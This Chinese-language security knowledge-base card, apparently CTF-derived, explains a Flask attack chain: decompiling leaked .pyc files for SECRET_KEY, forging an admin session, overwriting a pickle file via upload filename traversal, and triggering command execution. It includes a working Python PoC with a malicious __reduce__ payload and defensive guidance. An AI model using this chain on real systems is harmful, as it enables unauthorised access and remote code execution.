---
id: web-python-deserialization-flask-pyc-secret-upload-traversal-pickle-rce
title: Flask 打点链：__pycache__ 泄露 pyc 取 SECRET_KEY 伪造 admin 会话，上传文件名穿越投毒 pickle 文件触发 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: flask-pyc-secret-session-forge-upload-traversal-pickle-rce
tags:
- python
- flask
- pickle
- deserialization
- rce
- pyc
- secret-key
- session-forge
- upload
- path-traversal
- ctf
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:36:05+08:00'
  notes: 已对照原文全文核对：nginx /img../ 目录遍历取 __pycache__ pyc、反编译取 SECRET_KEY、伪造 admin 会话、/online 可预测 dat 命名、/upload 文件名穿越覆盖、/search pickle.load 触发与 sed 回填 flag 的调试脚本均与原文一致；与既有 flask 路径穿越签名 cookie、SSTI 泄密钥、Django FileBasedCache 等卡为不同链；原文未给组件版本；无未验证点
url: /docs/web/python/deserialization/web-python-deserialization-flask-pyc-secret-upload-traversal-pickle-rce/
draft: false
kb_aliases:
- pyc 泄露取 SECRET_KEY
- __pycache__ 源码泄露
- Flask 会话伪造
- 上传文件名穿越
- pickle 文件投毒
- Flask pickle RCE
---

## 一句话结论

当 Flask 服务只暴露字节码（`.py` 不可下载但 `__pycache__` 里的 `.pyc` 可下载/遍历）时，反编译 pyc 可拿到硬编码的 `SECRET_KEY`，用它给 `{"user":"admin"}` 重签 Flask 会话 cookie 即可通过仅靠 session 的管理员校验；进入管理功能后，若应用把数据 `pickle.dump` 到可预测命名的文件、而上传接口直接拼接用户文件名保存，就能用 `../` 文件名覆盖待反序列化文件，触发 `pickle.load` 执行任意命令。

## 原理

- **pyc 泄露替代源码**：Web 目录禁止下载 `.py` 时，Python 运行产生的 `__pycache__/*.pyc` 常仍在可访问目录（配合目录遍历/静态配置缺陷可下载）；`.pyc` 可用 uncompyle6/decompyle3/pycdc 等反编译回近似源码，暴露 `app.config["SECRET_KEY"]`、路由与业务逻辑。
- **Flask 会话伪造**：Flask 默认 session 是 itsdangerous 签名的客户端 cookie，服务端只验签不加密。持有 `SECRET_KEY` 即可对任意字典（如 `{"user":"admin"}`）签名，生成合法会话；应用若仅凭 `session['user']=='admin'` 判断管理员，即被绕过。
- **可预测的 pickle 文件**：示例 `/online` 接口把手机信息 `pickle.dump` 到 `./remote_mobile/{md5(IMEI+RAND)}.dat`——文件名由攻击者自己提交的 IMEI/RAND 计算，完全可预测；`/search`（管理员）读取该 `.dat` 并 `pickle.load`，即反序列化 sink。
- **上传文件名穿越**：`/upload` 用 `f.save('./img/'+f.filename)` 保存，未对文件名取 basename；提交文件名 `../remote_mobile/{sernum}.dat` 即可穿越到目标目录覆盖待反序列化文件。
- **命令执行与回显**：恶意 pickle 用 `__reduce__` 返回 `(eval, ("__import__('os').system(...)",))`，反序列化即执行命令。无直接回显时，payload 可用 `sed` 把另一个可读 `.dat` 中的占位串替换为命令输出，再请求 `/search` 让业务代码把该字段打印出来。
- **完整前置**：pyc/源码泄露是起点（本例经 nginx 目录遍历从木马 C2 服务器取得），SECRET_KEY 泄露是信任边界失守的关键，上传文件名未约束是投毒通道。

## 触发条件

- Flask 应用 `SECRET_KEY` 硬编码且源码/字节码可被下载（`__pycache__` 暴露、备份、目录遍历、镜像层等）。
- 存在把用户数据 pickle 存盘、且文件名可由用户输入预测的接口（或任意可写可读路径）。
- 存在上传接口直接使用用户提供的文件名拼接保存路径（未取 basename、未做 realpath 限制）。
- 存在对上述文件执行 `pickle.load` 的路由，且其权限仅靠 session 判断。

## 利用步骤

1. 通过目录遍历/静态暴露下载 `__pycache__` 中的 `.pyc`，反编译得到 `SECRET_KEY`、路由与管理员判断逻辑。
2. 用 `SECRET_KEY` 签发 `{"user":"admin"}` 的 Flask 会话 cookie（flask-unsign --sign 或 itsdangerous 自写），替换浏览器 cookie。
3. 调用 `/online` 一类接口生成两个可预测命名的 `.dat`：一个作为被覆盖目标，一个作为回显载体（内容含占位串）。
4. 构造恶意 pickle（`__reduce__` → eval/os.system），文件名写成 `../remote_mobile/{目标 sernum}.dat`，通过 `/upload` 覆盖目标文件。
5. 请求 `/search`（管理员会话）触发 `pickle.load`，命令执行；命令把 flag 写入/替换回显载体文件。
6. 再次请求 `/search` 读取回显载体，取回命令输出。

## PoC

```python
import requests, hashlib, pickle, json

# 1) 已从 pyc 反编译得到 SECRET_KEY，伪造 admin 会话（flask-unsign 等价示意）
#    flask-unsign --sign --secret '<SECRET_KEY>' --cookie '{"user":"admin"}'

class EXP:
    def __init__(self, sernum): self.sernum = sernum
    def __reduce__(self):
        cmd = ("__import__('os').system('a=`cat /*flag*`;"
               "sed -i \"s/{y}/$a/\" ./remote_mobile/{x}.dat')"
               ).format(x=self.sernum, y='a' * 40)
        return eval, (cmd,)

s = requests.Session()
s.cookies.set('session', '<伪造的 admin 会话 cookie>')

# 2) 用 /online 生成两个可预测命名的 .dat（IMEI/RAND 自己控制）
p1 = json.dumps({"makers": "aa", "IMEI": "1380000100", "RAND": "a" * 40})
p2 = json.dumps({"makers": "22", "IMEI": "1380000000", "RAND": "a" * 40})
s.post(URL + 'online', data=p1)
s.post(URL + 'online', data=p2)
f1 = hashlib.md5(("1380000100" + "a" * 40).encode()).hexdigest()
f2 = hashlib.md5(("1380000000" + "a" * 40).encode()).hexdigest()

# 3) 恶意 pickle 用 ../ 文件名覆盖 f1
with open('ff.dat', 'wb') as f:
    pickle.dump(EXP(f2), f)
s.post(URL + 'upload', files={'myfile': (f'../remote_mobile/{f1}.dat', open('ff.dat', 'rb'))})

# 4) /search 触发反序列化，再次 /search 读取被替换的 f2
s.post(URL + 'search', data={"serial": f1})
print(s.post(URL + 'search', data={"serial": f2}).text)
```

说明：原文调试脚本为 Python2 语义，以上为结构化复现；`/*flag*` 通配路径、占位串长度与文件命名需按目标调整，未在本机复跑。

## 变体与关联

- 待反序列化文件的投毒通道可替换：复制/移动接口（[[web-python-deserialization-django-filecache-upload-copy-trigger-pickle-rce]]）、压缩包解压、软链接等；本卡利用上传文件名穿越。
- 会话伪造机制与密钥来源：[[web-python-framework-flask-session-weak-secret-bruteforce-forge-enum]]（弱密钥爆破后伪造）、[[web-python-framework-flask-secret-key-nonget-branch-session-cookie-leak]]（密钥写进 cookie 泄露）；本卡为源码/字节码泄露。
- pyc 获取入口：[[web-generic-file-inclusion-nginx-alias-off-by-slash-traversal]]（`/img../` 目录遍历）。
- pickle 回显技巧：[[web-python-deserialization-flask-pickle-after-request-command-echo]]（注册 after_request 钩子回显）。
- 边界：SECRET_KEY 已轮换且未泄露、上传文件名做了 basename/realpath 限制、待反序列化文件不可被上传路径触达、或反序列化改用 JSON 时链断。

## 检测与防御

- 禁止 Web 可达目录存放 `__pycache__`/`.pyc` 与备份；`.py` 与字节码都不应进入静态目录。
- `SECRET_KEY` 使用强随机值并放入环境变量/密钥管理，泄露后立即轮换；管理员权限用服务端角色校验，不只依赖客户端会话字段。
- 上传接口对文件名取 basename、限制扩展名与保存目录，保存路径做 realpath 校验；上传目录不可被反序列化逻辑读取。
- 不要对用户可写文件执行 `pickle.load`；必须反序列化时使用 `RestrictedUnpickler` 白名单。
- 检测：请求中出现 `../` 文件名、`__pycache__`/`.pyc` 访问、pickle 魔数（`\x80\x04`/`\x80\x05`）文件写入；同一会话突然具备管理员行为；Web 进程拉起 shell/执行系统命令。
